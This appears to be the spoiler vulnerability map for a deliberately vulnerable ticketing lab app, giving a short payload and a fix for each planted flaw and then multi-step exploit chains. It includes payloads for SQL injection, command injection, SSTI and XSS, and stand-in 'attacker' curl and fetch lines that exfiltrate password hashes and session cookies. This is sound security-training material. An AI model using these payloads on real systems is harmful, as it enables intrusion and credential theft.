# Vulnerability map (spoilers)

Intentionally vulnerable. Intended for an isolated public test environment only (listens on 0.0.0.0 by default); never use real data. The app enforces a normal role model (user / agent / admin); the flaws below are the gaps in it.

Accounts: admin/admin123, agent/agent123, dave/agent456, alice/password1, bob/password2, carol/welcome1.
Reset codes are "emailed" to the server's stdout (`[mailer] ...`). Reset data: `./itsm-lab --reset`.

| # | OWASP | Where | How to find it | Fix |
|---|-------|-------|----------------|-----|
| 1 | A03 SQLi (auth bypass) | `POST /auth/login` username | `admin'--` (errors are generic, so confirm by behaviour/timing) | parameterise |
| 2 | A03/A01 SQLi, in-band (UNION) | `GET /tickets?q=` and `status=` | `q=x%') OR 1=1--` returns other users' tickets; `UNION SELECT` (9 columns) dumps other tables, e.g. users' hashes/api keys, straight into the ticket list | parameterise |
| 3 | A01 IDOR on comments | `POST /tickets/{id}/comments` has no scope check | comment on another user's ticket | reuse `canAccess` |
| 4 | A01 IDOR on attachments | `/attachments/{id}/download`, `/view`, upload to `/tickets/{id}/attachments` | iterate sequential ids | scope check |
| 5 | A01 IDOR on users | `GET /users/{id}` returns any user incl. `api_key` | change id | self/admin only |
| 6 | A01 Mass assignment (ticket) | `PUT /tickets/{id}` applies status/assignee/requester from the body for requesters | add `"status":"resolved","assignee_id":N` | allow-list by role |
| 7 | A01 Privilege escalation (profile) | `PUT /users/{id}` applies `role` from the body (self-edit allowed) | add `"role":"admin"`, re-login | ignore role unless admin |
| 8 | A01 Forced browsing | `/admin/export` and `/debug/config` need only a login; UI links are admin-only | request directly as a user | role check |
| 9 | A01 Forced browsing (unlinked) | `/debug/pprof/` unauthenticated | browse it | remove / protect |
| 10 | A07 JWT flaws | HS256 secret `secret`, `alg:none` accepted, `exp` ignored, role read from the token | forge `role:admin` | strong key, fixed alg, validate exp, re-read role |
| 11 | A04/A07 Weak password reset | 4-digit code, time-seeded, never expires, no attempt limit | brute force `/auth/reset-password` | long random single-use token, expiry, throttling |
| 12 | A02 Weak password storage | unsalted MD5 | crack hashes obtained via #1/#2/export | argon2/bcrypt |
| 13 | A03 Stored XSS | ticket description and comments rendered as HTML; only `<script>` tags are stripped | `<img src=x onerror=...>` | encode / real sanitiser |
| 14 | A03 Stored XSS via attachments | `/attachments/{id}/view` serves by file extension, same origin | upload `.html` / `.svg` | download-only, `nosniff`, separate origin |
| 15 | A04 Unrestricted upload | extension blacklist is case-sensitive | upload `shell.PHP` | allow-list, random names |
| 16 | A01 Path traversal (write) | upload uses the raw multipart filename | filename `../x` | `filepath.Base` |
| 17 | A01 Path traversal (read), filter bypass | `GET /files?name=` (undocumented, login required) | a single-pass strip of `../` is applied, so plain `../` fails; use `....//....//etc/passwd` | confine path |
| 18 | A10 SSRF | `POST /tickets/{id}/attachments/from-url` | `http://127.0.0.1:5432`, metadata IPs | allow-list, block internal ranges |
| 19 | A03 OS command injection | `POST /admin/ping` (admin) | `127.0.0.1; id` | no shell, validate host |
| 20 | A03 SSTI | `GET /admin/report?template=` (admin): unknown names parsed as Go templates | `{{.Config.JWTSecret}}`, `{{.Query "select ..."}}` | never parse user input |
| 21 | A03 Blind SQLi, out-of-band only | `POST /admin/import` YAML values concatenated into INSERTs. Import runs in a background goroutine and always returns 202: no errors, output or timing reach the caller | inject via a field, e.g. `x'); COPY (SELECT string_agg(password_md5,',') FROM users) TO PROGRAM 'curl http://attacker/?d=...'--` or `dblink_connect` (DB role is superuser). Needs a listener you control | parameterise; least-privilege DB role |
| 22 | A08 Untrusted data | the import trusts the document, including roles | import `role: admin` | validate / sign |
| 23 | A01 CSRF | session cookie accepted, no SameSite, JSON content-type not enforced | `text/plain` form POST | SameSite, tokens |
| 24 | A05 Misconfiguration | CORS reflects any Origin with credentials; no security headers | check headers | restrict origins |
| 25 | A04 Race condition | `POST /tickets/{id}/claim` check-then-act | parallel requests | conditional UPDATE |
| 26 | A09 Logging failures | login request bodies (passwords) logged; failed logins not logged | read stdout | log events, not secrets |
| 27 | A10 Open redirect | `GET /redirect?url=` (unlinked) | | allow-list |
| 28 | A05 Verbose errors | raw DB/JWT error text returned: `GET /users/abc` (pgx error), `listUsers`, and `invalid token: ...` (distinguishes malformed vs bad signature, a signing oracle for #10) | send malformed ids / tokens and read the `error` field | generic messages, log details server-side |

Where a class appears more than once, each entry is a different variation: SQLi is auth bypass (#1), in-band UNION (#2) and blind out-of-band (#21); path traversal is write (#16) vs read with a filter bypass (#17); IDOR is write (#3), file (#4) and record read (#5); XSS is DOM/HTML injection with a weak filter (#13) vs file-served (#14); forced browsing is login-only (#8) vs unauthenticated (#9).

Not implemented: A06 (vulnerable components, no old pinned dependencies yet), XXE (Go's `encoding/xml` doesn't resolve entities), and rate limiting is absent everywhere.

## Beyond the OWASP Top 10

Findings below don't map cleanly onto an A01-A10 category; given as CWE instead.

| # | CWE | Where | How to find it | Fix |
|---|-----|-------|----------------|-----|
| 29 | CWE-1004 Sensitive cookie without HttpOnly/Secure/SameSite | the `session` cookie set by `issue()` (auth.go) | `document.cookie` reads it from any page on the origin, incl. an XSS payload (#13/#14); it's also sent cross-site (feeds #23) | `HttpOnly; Secure; SameSite=Lax` |
| 30 | CWE-330/CWE-287 Predictable API key accepted as a second auth path | `X-API-Key` header, any endpoint; key = `md5(username+email)` (register) or a near-identical scheme for seed users (db.go) | compute the key offline from a known/guessed username+email and call the API with no password at all | random server-generated keys, hash them at rest, don't derive from public identifiers |
| 31 | CWE-203 Observable discrepancy / account enumeration | `POST /auth/register` | response differs for a taken username (`"could not create account (username may be taken)"`) vs free one; contrast with `/auth/forgot-password`, which is intentionally generic | generic response, or a uniqueness check that doesn't leak |
| 32 | CWE-400/CWE-776 Uncontrolled resource consumption (YAML) | `POST /admin/import` (admin) | request body is read with no size cap and parsed with `yaml.v3`, which expands anchors/aliases; a small "billion laughs"-style document can exhaust CPU/memory | cap body size, disable alias expansion or use a safe loader |
| 33 | CWE-400 Uncontrolled resource consumption (upload) | `POST /tickets/{id}/attachments` and `.../attachments/from-url` | no max size on the multipart body or the fetched response; repeat uploads or point `from-url` at a huge/slow response to fill disk or hold connections open | cap upload size, cap `from-url` response size and timeout |

## Exploit chains

Single findings above are each exploitable alone; these chains combine them for bigger impact. Numbers in brackets refer to the tables above.

- **C1 — unauthenticated → RCE.** Register a normal account, forge a JWT with `alg:none` and `role:admin` [#10]. Use it on `GET /admin/report?template={{.Config.JWTSecret}}` [#20] to read the real signing secret. Sign a *real* HS256 admin token with that secret, then hit `POST /admin/ping` with `127.0.0.1; id` [#19] for command execution — no cracked password needed anywhere.
- **C2 — self-service admin → blind exfiltration.** `PUT /users/{own_id}` with `"role":"admin"`, re-login [#7]. As admin, `POST /admin/import` with a YAML field containing `'); COPY (SELECT string_agg(password_md5,',') FROM users) TO PROGRAM 'curl http://attacker/?d=...'--` [#21] to exfiltrate every password hash out-of-band, since the endpoint never echoes rows or errors.
- **C3 — stored XSS → cookie theft → admin takeover.** Submit a ticket with `<img src=x onerror=fetch('//attacker/c?'+document.cookie)>` in the description [#13] (or an uploaded `.svg` [#14]); the cookie carries no `HttpOnly` [#29], so it reads straight out. Once an agent/admin opens the ticket, replay their stolen `session` cookie against any admin endpoint — full takeover without the attacker ever learning a password.
- **C4 — IDOR → API-key auth bypass.** `GET /users/{id}` as any logged-in user returns every user's `api_key` [#5], or it can be computed offline from username+email [#30]. Send it as `X-API-Key` on any request to act as that user, skipping JWT/password entirely — trivial if `{id}` happens to be an admin's.
- **C5 — config leak + SSRF → direct DB access.** `GET /debug/config` (any logged-in user) [#8/#28] returns `DATABASE_URL` with the Postgres credentials. `POST /tickets/{id}/attachments/from-url` against `http://127.0.0.1:5432` [#18] confirms the DB is reachable from the app host. Connect directly with the leaked credentials (`postgres://postgres:postgres@127.0.0.1:5432/itsm`) and read/write every table, bypassing every scope check the API enforces.
- **C6 — open redirect + CSRF → ticket tampering.** Send a victim agent a link through `GET /redirect?url=` [#27] so it appears to start on the trusted origin; it lands on an attacker page that auto-submits a `text/plain` form to `PUT /tickets/{id}` with `{"status":"resolved","assignee_id":<attacker>}` [#6, #23] using the victim's cookie (no `SameSite`, no CSRF token) — ticket reassigned without the victim noticing.
